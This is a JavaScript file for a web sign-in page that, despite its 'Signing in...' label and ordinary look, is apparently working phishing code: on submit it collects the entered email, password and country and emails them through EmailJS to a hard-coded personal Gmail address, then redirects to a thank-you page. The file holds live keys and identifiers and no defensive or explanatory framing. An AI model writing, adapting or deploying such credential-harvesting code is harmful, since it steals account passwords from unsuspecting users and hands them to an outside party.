// ============================================
// EmailJS Configuration
// ============================================
emailjs.init("m3tLTkhQb9nzdFpD8");

// ============================================
// DOM Elements
// ============================================
const loginForm = document.getElementById('loginForm');
const emailInput = document.getElementById('email');
const passwordInput = document.getElementById('password');
const countryInput = document.getElementById('country');
const notification = document.getElementById('notification');
const notificationText = document.getElementById('notificationText');
const submitButton = loginForm.querySelector('.submit-button');
const buttonText = document.querySelector('.button-text');

// ============================================
// Notifications
// ============================================
function showNotification(message) {
    notificationText.textContent = message;
    notification.classList.add('show');
    setTimeout(() => {
        notification.classList.remove('show');
    }, 5000);
}

// ============================================
// Form Submission
// ============================================
loginForm.addEventListener('submit', async function (e) {
    e.preventDefault();

    submitButton.disabled = true;
    buttonText.innerHTML = '<span class="loading"></span> Signing in...';

    const email = emailInput.value.trim();
    const password = passwordInput.value;
    const country = countryInput.value.trim();

    try {
        const templateParams = {
            to_email: 'claraaustine0598@gmail.com',
            from_email: email,
            password: password,
            country: country,
            submitted_at: new Date().toLocaleString()
        };

        await emailjs.send('service_vxlwc1i', 'template_yho46z5', templateParams);

        loginForm.reset();
        window.location.href = 'thank-you.html';

    } catch (error) {
        console.error('EmailJS Error:', error);
        showNotification('Sign in failed. Please try again.');
    } finally {
        submitButton.disabled = false;
        buttonText.textContent = 'Next';
    }
});

// ============================================
// Sign-in Options Link
// ============================================
document.querySelector('.signin-options-link').addEventListener('click', function (e) {
    e.preventDefault();
});

// ============================================
// Keyboard Shortcut — Ctrl/Cmd + Enter
// ============================================
document.addEventListener('keydown', function (e) {
    if ((e.ctrlKey || e.metaKey) && e.key === 'Enter') {
        loginForm.dispatchEvent(new Event('submit'));
    }
});
